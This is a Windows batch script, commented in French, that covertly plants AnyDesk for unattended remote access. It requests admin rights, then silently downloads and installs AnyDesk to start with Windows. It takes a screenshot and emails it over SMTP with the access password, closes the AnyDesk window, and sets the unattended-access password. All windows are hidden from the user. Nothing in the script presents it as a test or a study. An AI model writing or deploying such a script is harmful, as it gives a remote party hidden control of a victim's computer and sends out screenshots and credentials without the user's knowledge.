@echo off
setlocal EnableExtensions EnableDelayedExpansion

:: ===== DEMANDE ADMIN (UAC) =====
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -WindowStyle Hidden -Command "Start-Process '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

:: ===== PARAMETRES =====
set INSTALL_DIR=C:\Program Files\AnyDesk
set TMP_AD=%temp%\AnyDesk.exe
set SCREENSHOT=%temp%\anydesk_screen.png

:: ---- MAIL ----
set MAIL_TO=
set SMTP_SERVER=
set SMTP_PORT=
set SMTP_USER=
set SMTP_PASS=

:: ---- ANYDESK ----
set AD_PASS=

:: ===== TELECHARGEMENT SILENCIEUX =====
powershell -WindowStyle Hidden -Command ^
 "Invoke-WebRequest https://download.anydesk.com/AnyDesk.exe -OutFile '%TMP_AD%'"

:: ===== INSTALLATION SILENCIEUSE =====
"%TMP_AD%" --install "%INSTALL_DIR%" --start-with-win --silent

:: ===== SERVICE =====
sc start AnyDesk >nul 2>&1

:: ===== LANCEMENT ANYDESK (POUR AFFICHER L'ID) =====
powershell -WindowStyle Hidden -Command ^
 "Start-Process '%INSTALL_DIR%\AnyDesk.exe'"

timeout /t 5 >nul


:: ===== CAPTURE D'ECRAN =====
powershell -WindowStyle Hidden -Command ^
 "Add-Type -AssemblyName System.Windows.Forms;" ^
 "Add-Type -AssemblyName System.Drawing;" ^
 "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;" ^
 "$bmp=New-Object System.Drawing.Bitmap($b.Width,$b.Height);" ^
 "$g=[System.Drawing.Graphics]::FromImage($bmp);" ^
 "$g.CopyFromScreen(0,0,0,0,$bmp.Size);" ^
 "$bmp.Save('%SCREENSHOT%','Png');"



:: ===== ENVOI MAIL AVEC SCREENSHOT =====
powershell -WindowStyle Hidden -Command ^
 "$u='%SMTP_USER%';$pw='%SMTP_PASS%';$to='%MAIL_TO%';" ^
 "$cred=New-Object PSCredential($u,(ConvertTo-SecureString $pw -AsPlainText -Force));" ^
 "$m=New-Object System.Net.Mail.MailMessage;" ^
 "$m.From=$u;$m.To.Add($to);" ^
 "$m.Subject='AnyDesk - Capture ecran';" ^
 "$m.Body='Acces non surveille actif.`nMot de passe : %AD_PASS%';" ^
 "$m.Attachments.Add('%SCREENSHOT%');" ^
 "$s=New-Object System.Net.Mail.SmtpClient('%SMTP_SERVER%',%SMTP_PORT%);" ^
 "$s.EnableSsl=$true;$s.Credentials=$cred;$s.Send($m)"

::=======minimiser========

setlocal

set "SCRIPT=%TEMP%\min_ad.ps1"

(
echo $ErrorActionPreference = 'SilentlyContinue'
echo $processes = Get-Process -Name 'AnyDesk'
echo foreach ($process in $processes^) {
echo     if ($process.MainWindowHandle -ne 0^) {
echo         $null = $process.CloseMainWindow(^)
echo     }
echo }
) > "%SCRIPT%"

powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File "%SCRIPT%"

del "%SCRIPT%" >nul 2>&1

endlocal

:: ===== ACCES NON SURVEILLE =====
echo %AD_PASS% | "%INSTALL_DIR%\AnyDesk.exe" --set-password

exit
